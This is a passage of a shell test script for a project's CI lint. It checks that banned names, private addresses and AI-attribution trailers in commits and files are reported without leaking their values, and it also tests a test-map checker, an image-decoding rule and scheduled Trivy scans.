# an empty commit with those names and message; fails naming the short id and the part when the digests are planted
# (arguments 8-10, "" for none), and is not reported without them.
hist_case() {
  if [ -n "$5" ]; then
    GIT_AUTHOR_NAME="$2" GIT_COMMITTER_NAME="$3" GIT_AUTHOR_EMAIL=t@t GIT_COMMITTER_EMAIL=t@t git -c user.name=t -c user.email=t@t commit -q --allow-empty -m "$4" -m "$5"
  else
    GIT_AUTHOR_NAME="$2" GIT_COMMITTER_NAME="$3" GIT_AUTHOR_EMAIL=t@t GIT_COMMITTER_EMAIL=t@t git -c user.name=t -c user.email=t@t commit -q --allow-empty -m "$4"
  fi
  sid=$(git rev-parse --short HEAD)
  names_run "$8" "$9" "${10}"
  n_hist "$1 fails, naming $sid and its $6, not printing the value" "$sid" "$6" "$7" "${11}"
  names_run "" "" ""
  n_clean "$1: without the digest it is not reported"
  n_back
}
# The owner commits under their own name (#56, owner decision 4b), so a banned WORD in an author or committer name is
# not refused; logins and emails there are. hist_name_clean LABEL AUTHOR_NAME COMMITTER_NAME: passes with the word planted.
hist_name_clean() {
  GIT_AUTHOR_NAME="$2" GIT_COMMITTER_NAME="$3" GIT_AUTHOR_EMAIL=t@t GIT_COMMITTER_EMAIL=t@t git -c user.name=t -c user.email=t@t commit -q --allow-empty -m "name probe"
  names_run "$nw_d" "" ""
  n_clean "$1 is not reported, even with the word planted"
  n_back
}
hist_name_clean "a banned word in the author name" "$nwc Tester" t
hist_name_clean "a banned word in the committer name" t "$nwc Tester"
hist_case "a banned login as the author name" "$nl" t "name probe" "" "author" "committer" "" "$nl_d" "" "$nl"
hist_case "a banned login as the committer name" t "$nl" "name probe" "" "committer" "author" "" "$nl_d" "" "$nl"
hist_case "a banned email as the author name" "$ne" t "name probe" "" "author" "committer" "" "" "$ne_d" "$ne"
hist_case "a banned email as the committer name" t "$ne" "name probe" "" "committer" "author" "" "" "$ne_d" "$ne"
hist_case "a banned word in the commit subject" t t "the $nw case" "" "message" "author|committer" "$nw_d" "" "" "$nw"
hist_case "a banned word in the commit body" t t "message probe" "A line.

The $nw remark, late in the body." "message" "author|committer" "$nw_d" "" "" "$nw"
hist_case "a banned login in the commit body" t t "message probe" "Kept under /home/$nl/work." "message" "author|committer" "" "$nl_d" "" "$nl"
hist_case "a banned email in the commit body" t t "message probe" "Write to $ne about it." "message" "author|committer" "" "" "$ne_d" "$ne"
hist_case "a banned email in a Co-authored-by trailer" t t "message probe" "Co-authored-by: Pat Example <$ne>" "message" "author|committer" "" "" "$ne_d" "$ne"
# The name part of a Signed-off-by, Reviewed-by or Co-authored-by trailer may carry the banned word (r3 item 8); see the
# controls after case n54.
hist_case "a banned email in a Signed-off-by trailer" t t "message probe" "Signed-off-by: Pat Example <$ne>" "message" "author|committer" "" "" "$ne_d" "$ne"

# Cases n40-n52: AI attribution in a commit message is refused with no planted digest (item 7); the names are built from
# parts so this file holds no attribution line of its own.
c1="Cl""aude"; a1="Anth""ropic"; d1="anth""ropic.com"
attr_hit() { # attr_hit LABEL BODY
  git -c user.name=t -c user.email=t@t commit -q --allow-empty -m "attribution probe" -m "$2"
  sid=$(git rev-parse --short HEAD)
  names_run "" "" ""
  n_hit "$1 fails, naming $sid" "$sid"
  n_back
}
attr_clean() { # attr_clean LABEL BODY
  git -c user.name=t -c user.email=t@t commit -q --allow-empty -m "attribution probe" -m "$2"
  names_run "" "" ""
  n_clean "$1 is not reported"
  n_back
}
attr_hit "a Co-authored-by trailer naming $c1 with an $d1 address" "Co-authored-by: $c1 <noreply@$d1>"
attr_hit "a mixed-case Co-Authored-By trailer naming a $c1 model" "Co-Authored-By: $c1 Sonnet 4 <someone@example.invalid>"
attr_hit "a lower-case co-authored-by trailer naming $a1" "co-authored-by: $a1 Bot <bot@example.invalid>"
attr_hit "an upper-case CO-AUTHORED-BY trailer with only an $d1 address" "CO-AUTHORED-BY: Helper <helper@$d1>"
attr_hit "a Generated with line naming $c1" "Generated with [$c1 Code](https://example.invalid/tool)"
attr_hit "a lower-case generated with line naming $c1" "generated with $c1"
attr_hit "an upper-case GENERATED WITH AI line" "GENERATED WITH AI TOOLS"
attr_hit "a $c1-Session line" "$c1-Session: https://example.invalid/session/1"
attr_hit "a lower-case session line" "$(printf '%s' "$c1" | tr '[:upper:]' '[:lower:]')-session: abc123"
attr_clean "a Co-authored-by trailer naming a person" "Co-authored-by: Pat Example <pat@example.invalid>"
attr_clean "a Generated with line that names neither $c1 nor AI" "Generated with care from the template."
attr_clean "a commit message that only mentions $c1 in prose" "Document how $c1 reads the project file."

# Cases n53-n54: more private addresses in a tracked file (item 9), built from parts. Documentation ranges stay allowed.
v6() { _o=$1; shift; for _g in "$@"; do _o="$_o:$_g"; done; printf '%s' "$_o"; }
ll4="169.254"; ll4="$ll4.7.7"
ula=$(v6 fd7a 115c "" 1); ll6=$(v6 fe80 "" 1); doc6=$(v6 2001 db8 "" 1); doc4="192.0.2.7"
printf '%s\n' "link-local $ll4" "unique-local $ula" "link-local $ll6" "documentation $doc4 $doc6" >> README.md
ln=$(wc -l < README.md | tr -d ' ')
n_commit "link-local and unique-local addresses"
names_run "" "" ""
if [ "$rc" -ne 0 ] && ! names_ok && names_hit "README.md:$((ln - 3))" && names_hit "README.md:$((ln - 2))" && names_hit "README.md:$((ln - 1))" \
   && ! names_hit "README.md:$ln" && ! grep -qF "$ll4" "$out" && ! grep -qF "$ula" "$out" && ! grep -qF "$ll6" "$out"; then
  echo "ok   link-local IPv4, unique-local and link-local IPv6 fail with their own lines; the documentation line is not named"
else
  n_fail "link-local IPv4, unique-local and link-local IPv6 fail (exit $rc, want README.md:$((ln - 3)), $((ln - 2)) and $((ln - 1)) named, README.md:$ln not, no address printed)"
fi
n_back
printf '%s\n' "documentation $doc4 $doc6" >> README.md
n_commit "documentation addresses only"
names_run "" "" ""
n_clean "the documentation ranges (IPv4 and IPv6) are not reported"
n_back

# ---- Round 3 (#60 re-review, specs/names-r3.md). Invented values only, built from parts.

# Item 1: no report prints a raw path that holds a banned value, whatever the file holds. n_leak KIND HIDDEN, after the
# files are committed: the guard fails, prints no HIDDEN value anywhere (the path included), shows *** for the masked
# part, and (for a word or login) passes again without the digest.
n_leak() {
  case "$2" in w) names_run "$nw_d" "" "" ;; l) names_run "" "$nl_d" "" ;; n) names_run "" "" "" ;; esac
  n_hit "$1 fails, printing no banned value anywhere" "" "$3"
  grep -q '\*\*\*' "$names_out" || n_fail "$1 (want the path shown with the value masked as ***)"
  if [ "$2" != n ]; then names_run "" "" ""; n_clean "$1: without the digest it is not reported"; fi
  n_back
}
bin_file() { # bin_file PATH TEXT: NUL bytes around the text
  mkdir -p "$(dirname "$1")"
  node -e 'require("fs").writeFileSync(process.argv[1], Buffer.concat([Buffer.from([0, 1, 2]), Buffer.from(process.argv[2]), Buffer.from([0, 3])]))' "$1" "$2"
}
mkdir -p "docs/$nw"; printf 'the %s case\n' "$nw" > "docs/$nw/notes.txt"
n_commit "a word in a folder name and in the content"
n_leak "a banned word in a folder name whose file also holds it" w "$nw"
bin_file "docs/$nw/data.bin" "the $nw case"
n_commit "a binary file under a banned folder"
n_leak "a binary file holding a banned word under a folder named after it" w "$nw"
mkdir -p "docs/$nw"
node -e 'const fs = require("fs"); fs.writeFileSync(process.argv[1], Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from("the " + process.argv[2] + " case\n", "utf16le")]))' "docs/$nw/u16.txt" "$nw"
n_commit "a UTF-16 file under a banned folder"
n_leak "a UTF-16 file holding a banned word under a folder named after it" w "$nw"
mkdir -p "docs/notes-$nw"; printf 'the %s case\n' "$nw" > "docs/notes-$nw/x.txt"; bin_file "docs/notes-$nw/y.bin" "the $nw case"
n_commit "a banned word inside a longer folder name"
n_leak "a banned word inside a longer folder name, in a text and a binary file" w "$nw"
mkdir -p "home/$nl"; printf 'under /home/%s/work\n' "$nl" > "home/$nl/x.txt"; bin_file "home/$nl/y.bin" "under /home/$nl/work"
n_commit "a banned login folder with hits inside"
n_leak "a text and a binary file under home/<login> holding the login" l "$nl"
a=10; mkdir -p docs; printf 'host %s.0.0.7\n' "$a" > "docs/host-$a.0.0.7.txt"
n_commit "a private address in a file name and in the content"
n_leak "a private address in a file name whose content also holds it" n "$a.0.0.7"
bin_file "docs/host-$a.0.0.7.bin" "host $a.0.0.7"
n_commit "a binary file named after a private address"
n_leak "a binary file named after a private address and holding it" n "$a.0.0.7"
mkdir -p "docs/$a.0.0.7"; printf 'host %s.0.0.7\n' "$a" > "docs/$a.0.0.7/notes.txt"; bin_file "docs/$a.0.0.7/data.bin" "host $a.0.0.7"
n_commit "a private address as a folder name, with hits inside"
n_leak "a text and a binary file under a folder named after a private address" n "$a.0.0.7"

# Item 5: a banned login as the local part of an author or committer email (git's automatic <login>@<host>.local).
login_email() { # login_email LABEL AUTHOR_EMAIL COMMITTER_EMAIL PART NOTPART
  GIT_AUTHOR_NAME=t GIT_COMMITTER_NAME=t GIT_AUTHOR_EMAIL="$2" GIT_COMMITTER_EMAIL="$3" git -c user.name=t -c user.email=t@t commit -q --allow-empty -m "email probe"
  sid=$(git rev-parse --short HEAD)
  names_run "" "$nl_d" ""
  n_hist "$1 fails, naming $sid and its $4, not printing the login" "$sid" "$4" "$5" "$nl"
  names_run "" "" ""
  n_clean "$1: without the digest it is not reported"
  n_back
}
login_email "a banned login as the local part of the author email" "$nl@anyhost.local" t@t author committer
login_email "a banned login as the local part of the committer email" t@t "$nl@anyhost.local" committer author
login_email "a banned login in capitals as the local part of the author email" "$(printf '%s' "$nl" | tr '[:lower:]' '[:upper:]')@Anyhost.Local" t@t author committer
GIT_AUTHOR_NAME=t GIT_COMMITTER_NAME=t GIT_AUTHOR_EMAIL="${nl}xyz@anyhost.local" GIT_COMMITTER_EMAIL=t@t git -c user.name=t -c user.email=t@t commit -q --allow-empty -m "email probe"
names_run "" "$nl_d" ""
n_clean "a longer login as the local part of the author email is not the banned one"
n_back

# Cases for #132 (written from its spec note, before the fix): a listed bot identity (display name + sha256 of its email) is
# not reported when a banned-login name comes with that identity's own email, and only then. The list is injected for tests
# as NO_REAL_NAMES_EXTRA_BOT_IDENTITIES="<name>:<sha256 of the lower-cased email>[,<name>:<digest>...]" (assumed hook).
# Invented values only; the "banned login" is the probe login planted by digest, as in the cases above.
nl2="zyx""loginr"; nl2_d=$(sha "$nl2")
bot_email="bot.probe""@example.invalid"; bot_d=$(sha "$bot_email")
bot_other="other.probe""@example.invalid"
bot_run() { # bot_run LOGIN_DIGESTS: the bot list holds the probe login with bot_email's digest
  rc=0
  NO_REAL_NAMES_EXTRA_LOGIN_DIGESTS="$1" NO_REAL_NAMES_EXTRA_BOT_IDENTITIES="$nl:$bot_d" sh tools/ci/lint.sh names > "$out" 2>&1 || rc=$?
  awk '/^== /{on=0} /^== no real names/{on=1} on' "$out" > "$names_out"
}
bot_commit() { # bot_commit NAME EMAIL: author and committer both
  GIT_AUTHOR_NAME="$1" GIT_COMMITTER_NAME="$1" GIT_AUTHOR_EMAIL="$2" GIT_COMMITTER_EMAIL="$2" git -c user.name=t -c user.email=t@t commit -q --allow-empty -m "bot probe"
  sid=$(git rev-parse --short HEAD)
}

# Bot case 1: the listed name with its own email passes.
bot_commit "$nl" "$bot_email"
bot_run "$nl_d"
n_clean "a listed name with its email passes"
n_back

# Bot case 2: the listed name with another email is reported as a login.
bot_commit "$nl" "$bot_other"
bot_run "$nl_d"
n_hist "the listed name with another email fails as a login, naming $sid and author" "$sid" "author \\(login" "" "$nl" "$bot_other"
n_back

# Bot case 3: another banned-login name with the listed email is reported.
bot_commit "$nl2" "$bot_email"
bot_run "$nl_d,$nl2_d"
n_hist "another banned-login name with the listed email fails, naming $sid and author" "$sid" "author \\(login" "" "$nl2"
n_back

# Bot case 4: a listed email whose local part is a banned login is still reported.
bot_login_email="$nl@example.invalid"
bot_commit "$nl" "$bot_login_email"
rc=0
NO_REAL_NAMES_EXTRA_LOGIN_DIGESTS="$nl_d" NO_REAL_NAMES_EXTRA_BOT_IDENTITIES="$nl:$(sha "$bot_login_email")" sh tools/ci/lint.sh names > "$out" 2>&1 || rc=$?
awk '/^== /{on=0} /^== no real names/{on=1} on' "$out" > "$names_out"
n_hist "a listed email whose local part is a banned login still fails, naming $sid and author" "$sid" "author \\(login" "" "$nl"
n_back

# Item 6: private addresses in a commit message are refused, in the subject, the body and a trailer. Documentation ranges
# stay allowed.
msg_addr() { # msg_addr LABEL SUBJECT BODY HIDDEN
  if [ -n "$3" ]; then git -c user.name=t -c user.email=t@t commit -q --allow-empty -m "$2" -m "$3"; else git -c user.name=t -c user.email=t@t commit -q --allow-empty -m "$2"; fi
  sid=$(git rev-parse --short HEAD)
  names_run "" "" ""
  n_hist "$1 fails, naming $sid and its message, not printing the address" "$sid" "message" "author|committer" "$4"
  n_back
}
pa="10"; pa="$pa.0.0.7"; pl="169.254"; pl="$pl.7.7"
msg_addr "a private IPv4 address in a commit subject" "move to $pa today" "" "$pa"
msg_addr "a private IPv4 address in a commit body" "address probe" "The service answers on $pa now." "$pa"
msg_addr "a link-local IPv4 address in a commit body" "address probe" "Seen at $pl once." "$pl"
msg_addr "a unique-local IPv6 address in a commit body" "address probe" "Listening on $ula now." "$ula"
msg_addr "a unique-local IPv6 address followed by a colon in a commit body" "address probe" "Refused at $ula: no route." "$ula"
msg_addr "a link-local IPv6 address in a commit body" "address probe" "Seen at $ll6 once." "$ll6"
msg_addr "a private address inside a trailer" "address probe" "Signed-off-by: Pat Example <t@t>
Note: reached $pa" "$pa"
git -c user.name=t -c user.email=t@t commit -q --allow-empty -m "documentation addresses" -m "Seen at $doc4 and $doc6 only."
names_run "" "" ""
n_clean "documentation addresses (IPv4 and IPv6) in a commit message are not reported"
n_back

# Item 9: the exact names of the private ranges are not reported in a commit message; a narrower range is. Built from parts.
r6="fc00:"; r6="$r6:/7"; r4="10.0.0"; r4="$r4.0/8"; r4b="192.168"; r4b="$r4b.0.0/16"
git -c user.name=t -c user.email=t@t commit -q --allow-empty -m "private range names" -m "The ranges $r6, $r4 and $r4b are public names."
names_run "" "" ""
n_clean "the exact private range names in a commit message are not reported"
n_back
nr4="192.168"; nr4="$nr4.7.0/24"; nr6="fd7a:115c"; nr6="$nr6::/48"
msg_addr "a narrower private IPv4 range in a commit body" "address probe" "Use the range $nr4 for it." "${nr4%/*}"
msg_addr "a narrower private IPv6 range in a commit body" "address probe" "Use the range $nr6 for it." "${nr6%/*}"

# Item 7: AI attribution in a Co-authored-by trailer also covers model and assistant names, and openai.com addresses,
# in any letter case. Names are built from parts. A person's name there, and prose that only mentions a model, pass.
ml="Fa""ble Op""us Son""net Hai""ku G""PT Chat""GPT Open""AI Cod""ex Gem""ini Copi""lot"
for m in $ml; do
  attr_hit "a Co-authored-by trailer naming $m" "Co-authored-by: $m 4 <noreply@example.invalid>"
  attr_hit "a Co-authored-by trailer naming $m in capitals" "CO-AUTHORED-BY: $(printf '%s' "$m" | tr '[:lower:]' '[:upper:]') <noreply@example.invalid>"
  attr_hit "a lower-case co-authored-by trailer naming $m" "co-authored-by: $(printf '%s' "$m" | tr '[:upper:]' '[:lower:]') Bot <bot@example.invalid>"
done
attr_hit "a Co-authored-by trailer with only an open""ai.com address" "Co-authored-by: Helper <helper@open""ai.com>"
attr_hit "a Co-authored-by trailer with only an OPEN""AI.COM address" "Co-Authored-By: Helper <helper@OPEN""AI.COM>"
attr_clean "a Co-authored-by trailer naming a person, with the other models' words absent" "Co-authored-by: Pat Example <pat@example.invalid>"
attr_clean "a commit message that only mentions Cod""ex in prose" "Port the Cod""ex loader to the new layout."
attr_clean "a commit message that only mentions Gem""ini and Open""AI in prose" "Compare Gem""ini and Open""AI pricing."

# Item 8: the banned WORD in the name part of a Signed-off-by, Reviewed-by or Co-authored-by trailer is allowed (an
# owner signs under their own name); a banned email or login in those trailers is refused.
trailer_clean() { # trailer_clean LABEL TRAILER
  git -c user.name=t -c user.email=t@t commit -q --allow-empty -m "trailer probe" -m "$2"
  names_run "$nw_d" "" ""
  n_clean "$1 is not reported, even with the word planted"
  n_back
}
trailer_clean "a banned word in the name of a Signed-off-by trailer" "Signed-off-by: $nwc Tester <t@t>"
trailer_clean "a banned word in the name of a lower-case signed-off-by trailer" "signed-off-by: $nwc Tester <t@t>"
trailer_clean "a banned word in the name of a Reviewed-by trailer" "Reviewed-by: $nwc Tester <t@t>"
trailer_clean "a banned word in the name of a Co-authored-by trailer" "Co-authored-by: $nwc Tester <t@example.invalid>"
trailer_clean "a banned word in the name of a Co-authored-by trailer, upper-case" "CO-AUTHORED-BY: $(printf '%s' "$nwc" | tr '[:lower:]' '[:upper:]') <t@example.invalid>"
hist_case "a banned word in the body next to a trailer holding the word in a name" t t "message probe" "The $nw remark.

Signed-off-by: $nwc Tester <t@t>" "message" "author|committer" "$nw_d" "" "" "$nw"
hist_case "a banned email in a Reviewed-by trailer" t t "message probe" "Reviewed-by: Pat Example <$ne>" "message" "author|committer" "" "" "$ne_d" "$ne"
hist_case "a banned login as the local part of a Signed-off-by email" t t "message probe" "Signed-off-by: Pat Example <$nl@anyhost.local>" "message" "author|committer" "" "$nl_d" "" "$nl"
hist_case "a banned login as the local part of a Co-authored-by email" t t "message probe" "Co-authored-by: Pat Example <$nl@anyhost.local>" "message" "author|committer" "" "$nl_d" "" "$nl"
hist_case "a banned login as the name in a Reviewed-by trailer" t t "message probe" "Reviewed-by: $nl <t@t>" "message" "author|committer" "" "$nl_d" "" "$nl"
rm -f "$names_out"

# Cases (t0)-(t16) judge section test-map (ADR-0005 section 2, #95): tools/ci/test-map-check.mjs keeps
# tools/ci/test-map.json honest. Every tracked file matches a group ("unmapped: <path>" otherwise), every pattern
# matches a tracked file, every tools/ci/*-test.mjs, *-test.sh, journey.mjs and freeze.mjs is named in exactly one
# place (the map's tests, node-tests.sh, or a lint job's script in .gitlab-ci.yml), and every map test exists, has
# groups that exist (never all or none), a browser, gates within its browsers and seconds for each browser. Each
# refusal is paired with the case it must accept. tm_case <label> ok|fail <named> <shell> <js>: <shell> changes the
# tree, <js> edits m (the parsed map) and must change it; a refusal must exit 1 with <named> (an extended regular
# expression) on a line of the section's output; an acceptance must exit 0.
tm_map=tools/ci/test-map.json
tm_base=$(git rev-parse HEAD)
tm_back() { git add -A; git reset -q --hard "$tm_base"; }
# shellcheck disable=SC2329 # called through eval in tm_case
tm_node_test() { # tm_node_test NAME: add NAME to node-tests.sh's list
  sed -i "s/; do\$/ $1; do/" tools/ci/node-tests.sh && grep -q " $1; do\$" tools/ci/node-tests.sh
}
tm_case() {
  if [ ! -f "$tm_map" ]; then echo "FAIL $1 ($tm_map missing)"; failed=1; return; fi
  eval "$4" || { echo "FAIL $1 (the test change did not apply)"; failed=1; tm_back; return; }
  if [ -n "$5" ]; then
    F="$tm_map" JS="$5" node -e '
      const fs = require("fs");
      const m = JSON.parse(fs.readFileSync(process.env.F, "utf8")); const before = JSON.stringify(m);
      new Function("m", process.env.JS)(m);
      if (JSON.stringify(m) === before) { console.error("the edit changed nothing"); process.exit(3); }
      fs.writeFileSync(process.env.F, JSON.stringify(m, null, 2) + "\n");
    ' || { echo "FAIL $1 (the map edit did not apply)"; failed=1; tm_back; return; }
  fi
  commit_all "$1"
  lint_to_out test-map
  if [ "$2" = ok ]; then
    if [ "$rc" -eq 0 ]; then
      echo "ok   $1 passes"
    else
      echo "FAIL $1 passes (exit $rc, want 0)"; sed 's/^/     /' "$out"; failed=1
    fi
  elif [ "$rc" -eq 1 ] && grep -Eq -- "$3" "$out"; then
    echo "ok   $1 fails"
  else
    echo "FAIL $1 fails (exit $rc, want 1 naming $3)"; sed 's/^/     /' "$out"; failed=1
  fi
  tm_back
}
tm_new='printf "export {};\n" > assets/js/new.js'
tm_zzz='printf "process.exit(0);\n" > tools/ci/zzz-test.mjs'
tm_rename='git mv assets/js/law.js assets/js/rules.js'
tm_swap='const g = Object.values(m.groups).find((a) => a.includes("assets/js/law.js")); g[g.indexOf("assets/js/law.js")] = "assets/js/rules.js";'
tm_case "(t0) the committed tree: the map is complete" ok "" ":" ""
tm_case "(t1) a new site module in no group" fail "unmapped.*assets/js/new\.js" "$tm_new" ""
tm_case "(t2) the same module added to a group" ok "" "$tm_new" 'm.groups.home.push("assets/js/new.js");'
tm_case "(t3) a pattern that matches no tracked file" fail "assets/js/gone\.js" ":" 'm.groups.home.push("assets/js/gone.js");'
tm_case "(t4) a file renamed with its old pattern left behind" fail "assets/js/law\.js" "$tm_rename" ""
tm_case "(t5) the same rename with the pattern renamed too" ok "" "$tm_rename" "$tm_swap"
tm_case "(t6) a test file (mapped in none) named nowhere" fail "tools/ci/zzz-test\.mjs" "$tm_zzz" 'm.groups.none.push("tools/ci/zzz-test.mjs");'
tm_case "(t7) the same test named once, in node-tests.sh" ok "" "$tm_zzz && tm_node_test zzz" 'm.groups.none.push("tools/ci/zzz-test.mjs");'
tm_case "(t8) a test in a lint job's script and in node-tests.sh" fail "tools/ci/coverage-test\.mjs" "tm_node_test coverage" ""
tm_case "(t9) a map test also in node-tests.sh" fail "tools/ci/csp-test\.mjs" "tm_node_test csp" ""
tm_case "(t10) a test in all" fail "csp.*all|all.*csp" ":" 'm.tests.csp.groups.push("all");'
tm_case "(t11) a test in none" fail "csp.*none|none.*csp" ":" 'm.tests.csp.groups.push("none");'
tm_case "(t12) a map test whose file is not on disk" fail "nosuch-test\.mjs" ":" 'm.tests.csp.file = "tools/ci/nosuch-test.mjs";'
tm_case "(t13) a map test in a group that does not exist" fail "nosuch" ":" 'm.tests.csp.groups.push("nosuch");'
tm_case "(t14) a map test with no browser" fail "csp([^-]|$)" ":" 'm.tests.csp.browsers = []; m.tests.csp.gates = []; m.tests.csp.seconds = {};'
tm_case "(t15) a map test gating in a browser it does not run in" fail "freeze" ":" 'm.tests.freeze.gates = ["chromium", "firefox"];'
tm_case "(t16) a map test with no seconds for one of its browsers" fail "csp([^-]|$)" ":" 'delete m.tests.csp.seconds.firefox;'

# Cases (p8a)-(p8h) judge the picture-decoding rule of the same section's neighbours (#113, ADR-0004 6e.2, test P8): under
# assets/door/ and assets/js/, a createImageBitmap( whose first argument is a blob (the spellings createImageBitmap(b,
# createImageBitmap(b) createImageBitmap(blob and .then(createImageBitmap)) may be written in assets/door/page.js only:
# every other site picture goes through fetchBitmap, so the route (the image loader on Firefox) is chosen in one place.
# A planted occurrence elsewhere fails the lint with a line naming the file; a crop from a bitmap (first argument a
# bitmap) and the same call in page.js pass, and so does the committed tree. The whole lint runs, whichever section holds
# the rule.
p8_case() { # p8_case <label> <file> <line> <named>: the line appended to the file must fail the lint, naming <named>
  printf '%s\n' "$3" >> "$2"
  commit_all "$1"
  lint_to_out
  if [ "$rc" -ne 0 ] && grep -q -- "$4" "$out"; then
    echo "ok   $1 fails"
  else
    echo "FAIL $1 fails (exit $rc, want non-zero naming $4)"; sed 's/^/     /' "$out"; failed=1
  fi
  git reset -q --hard HEAD~1
}
p8_ok() { # p8_ok <label> <file> <line>: the line appended to the file must leave the whole lint passing
  printf '%s\n' "$3" >> "$2"
  commit_all "$1"
  lint_to_out
  if [ "$rc" -eq 0 ]; then
    echo "ok   $1 passes"
  else
    echo "FAIL $1 passes (exit $rc, want 0)"; sed 's/^/     /' "$out"; failed=1
  fi
  git reset -q --hard HEAD~1
}
p8_case "(p8a) createImageBitmap(b, ...) of a blob in assets/js/world.js" assets/js/world.js 'export const P8A = (/** @type {Blob} */ b) => createImageBitmap(b, { premultiplyAlpha: "none" });' "assets/js/world.js"
p8_case "(p8b) createImageBitmap(b) of a blob in assets/js/world.js" assets/js/world.js 'export const P8B = (/** @type {Blob} */ b) => createImageBitmap(b);' "assets/js/world.js"
p8_case "(p8c) createImageBitmap(blob in assets/js/world.js" assets/js/world.js 'export const P8C = (/** @type {Blob} */ blob) => createImageBitmap(blob, {});' "assets/js/world.js"
p8_case "(p8d) .then(createImageBitmap) in assets/js/world.js" assets/js/world.js 'export const P8D = (/** @type {Promise<Blob>} */ p) => p.then(createImageBitmap);' "assets/js/world.js"
p8_case "(p8e) createImageBitmap(b, ...) of a blob in a door module other than page.js" assets/door/stars.js 'export const P8E = (/** @type {Blob} */ b) => createImageBitmap(b, {});' "assets/door/stars.js"
p8_case "(p8f) createImageBitmap(blob) in assets/js/planets3d.js" assets/js/planets3d.js 'export const P8F = (/** @type {Blob} */ blob) => createImageBitmap(blob);' "assets/js/planets3d.js"
p8_ok "(p8g) a crop from a bitmap in assets/js/world.js" assets/js/world.js 'export const P8G = (/** @type {ImageBitmap} */ bmp) => createImageBitmap(bmp, 0, 0, 64, 64);'
p8_ok "(p8h) the blob call in assets/door/page.js, where it belongs" assets/door/page.js 'export const P8H = (/** @type {Blob} */ blob) => createImageBitmap(blob, {});'
lint_to_out
if [ "$rc" -eq 0 ]; then
  echo "ok   (p8i) the committed tree passes the whole lint"
else
  echo "FAIL (p8i) the committed tree passes the whole lint (exit $rc, want 0)"; sed 's/^/     /' "$out"; failed=1
fi

# Case (d-s1) (D-S1, #138): .gitlab-ci.yml says a newly published CVE fails the daily Trivy run "and not an unrelated
# merge request". Every job that runs trivy is judged by running its script lines with a stand-in `trivy` that logs
# its arguments, once with CI_PIPELINE_SOURCE=schedule and once with merge_request_event and push: the vulnerability
# scan (--scanners without it, or with vuln) must carry --exit-code 1 on the schedule, and --exit-code 0 (or none) in a
# pipeline that is not the schedule, unless that pipeline's rules leave the job out (when: never, no rule) or let it
# fail (allow_failure: true). Secrets and licences always block, so a scan of those only is not judged. A script that
# merely mentions CI_PIPELINE_SOURCE, or that swaps the two branches, therefore fails. Read from the committed file
# with the js-yaml the lint uses.
cat > "$cspjs.trivy" <<'JS'
const fs = require("fs"), os = require("os"), path = require("path"), cp = require("child_process"), yaml = require("js-yaml");
const ref = yaml.defineSequenceTag("!reference", { create: () => [], addItem: (c, i) => { c.push(i); }, finalize: (c) => ({ "!reference": c }), identify: () => false });
const doc = yaml.load(fs.readFileSync(".gitlab-ci.yml", "utf8"), { schema: yaml.CORE_SCHEMA.withTags(ref) });
const lines = (v) => (Array.isArray(v) ? v.flat(Infinity) : [v]).filter((x) => typeof x === "string");
const dir = fs.mkdtempSync(path.join(os.tmpdir(), "trivy-shim-")), log = path.join(dir, "log");
fs.writeFileSync(path.join(dir, "trivy"), "#!/bin/sh\necho \"$*\" >> \"$TRIVY_LOG\"\n", { mode: 0o755 });
// the vulnerability scans a job's script makes in a pipeline of this source, with the --exit-code each carries
const scans = (job, source) => {
  fs.writeFileSync(log, "");
  for (const l of lines(job.script)) cp.spawnSync("sh", ["-c", l], { env: { PATH: dir + ":" + process.env.PATH, CI_PIPELINE_SOURCE: source, TRIVY: "true", TRIVY_LOG: log, CI_PROJECT_DIR: process.cwd() } });
  return fs.readFileSync(log, "utf8").split("\n").filter(Boolean).map((a) => {
    const sc = /--scanners[ =](\S+)/.exec(a), code = /--exit-code[ =](\S+)/.exec(a);
    return { vuln: !sc || sc[1].split(",").includes("vuln"), code: code ? code[1] : "0", args: a };
  }).filter((c) => c.vuln);
};
const bad = [];
let jobs = 0;
for (const [name, job] of Object.entries(doc)) {
  if (!job || typeof job !== "object" || !job.script || !lines(job.script).some((l) => /\btrivy\b/.test(l))) continue;
  jobs++;
  if (!scans(job, "schedule").some((c) => c.code === "1")) bad.push(name + ": its daily schedule run has no vulnerability scan with --exit-code 1, so a new CVE would not fail it");
  // the first rule that matches a pipeline that is not the schedule: no `if`, or an `if` that does not ask for the schedule
  const rule = (job.rules || []).find((r) => r && !r["!reference"] && !(typeof r.if === "string" && /==\s*"schedule"/.test(r.if)));
  if (!rule || rule.when === "never" || rule.allow_failure === true) continue;
  for (const src of ["merge_request_event", "push"]) for (const c of scans(job, src)) if (c.code !== "0") bad.push(name + ": a " + src + " pipeline runs a vulnerability scan with --exit-code " + c.code + ", so a new CVE fails an unrelated pipeline");
}
fs.rmSync(dir, { recursive: true, force: true });
if (jobs === 0) { console.log("no job runs trivy"); process.exit(2); }
if (bad.length) { console.log(bad.join("\n")); process.exit(1); }
JS
rc=0
node "$cspjs.trivy" > "$out" 2>&1 || rc=$?
if [ "$rc" -eq 0 ]; then
  echo "ok   (d-s1) a new CVE fails the daily Trivy run only, not an unrelated pipeline"
else
  echo "FAIL (d-s1) a new CVE fails the daily Trivy run only, not an unrelated pipeline (exit $rc)"; sed 's/^/     /' "$out"; failed=1
fi
# the same judgement on planted scripts: the branches swapped, and a comment that only names CI_PIPELINE_SOURCE (both fail),
# and the committed script's own shape (control, passes)
trivy_case() { # trivy_case <label> <want: 0 or 1> <js: edits y>
  F=.gitlab-ci.yml JS="$3" node -e '
    const fs = require("fs"); let y = fs.readFileSync(process.env.F, "utf8"); const before = y;
    y = new Function("y", process.env.JS + "; return y;")(y);
    if (y === before) { console.error("the edit changed nothing"); process.exit(3); }
    fs.writeFileSync(process.env.F, y);
  ' || { echo "FAIL $1 (the test edit did not apply)"; failed=1; return; }
  commit_all "$1"
  rc=0
  node "$cspjs.trivy" > "$out" 2>&1 || rc=$?
  if [ "$rc" -eq "$2" ]; then
    echo "ok   $1 (exit $rc)"
  else
    echo "FAIL $1 (exit $rc, want $2)"; sed 's/^/     /' "$out"; failed=1
  fi
  git reset -q --hard HEAD~1
}
trivy_case "(d-s1b) scan:trivy with the exit codes swapped between schedule and the rest fails" 1 '
  y = y.replace("= schedule ]; then vuln_exit=\"--exit-code 1\"; else vuln_exit=\"--exit-code 0\"; fi", "= schedule ]; then vuln_exit=\"--exit-code 0\"; else vuln_exit=\"--exit-code 1\"; fi");'
trivy_case "(d-s1c) scan:trivy with --exit-code 1 on every pipeline and a comment naming CI_PIPELINE_SOURCE fails" 1 '
